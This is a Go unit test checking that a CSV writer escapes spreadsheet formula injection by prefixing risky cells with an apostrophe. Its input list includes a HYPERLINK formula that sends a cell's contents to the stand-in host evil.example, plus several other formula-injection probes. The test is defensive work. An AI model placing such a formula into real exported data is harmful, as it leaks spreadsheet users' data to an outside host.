package consumer

import (
	"bytes"
	"encoding/csv"
	"testing"

	"github.com/stretchr/testify/assert"
	"github.com/stretchr/testify/require"
)

func TestWriteCSVRecordEscapesFormulas(t *testing.T) {
	in := []string{
		`=HYPERLINK("https://evil.example/?d="&A2,"x")`,
		"+1+2",
		"-2+3",
		"@SUM(A1)",
		"\tcmd",
		"\rcmd",
		"-12.5",
		"+7",
		"-1e5",
		"-Inf",
		"plain",
		"",
		"a=b",
	}
	want := []string{
		`'=HYPERLINK("https://evil.example/?d="&A2,"x")`,
		"'+1+2",
		"'-2+3",
		"'@SUM(A1)",
		"'\tcmd",
		"'\rcmd",
		"-12.5",
		"+7",
		"-1e5",
		"'-Inf",
		"plain",
		"",
		"a=b",
	}

	var buf bytes.Buffer
	w := csv.NewWriter(&buf)
	require.NoError(t, writeCSVRecord(w, in))
	w.Flush()
	require.NoError(t, w.Error())

	got, err := csv.NewReader(&buf).Read()
	require.NoError(t, err)
	assert.Equal(t, want, got)
}
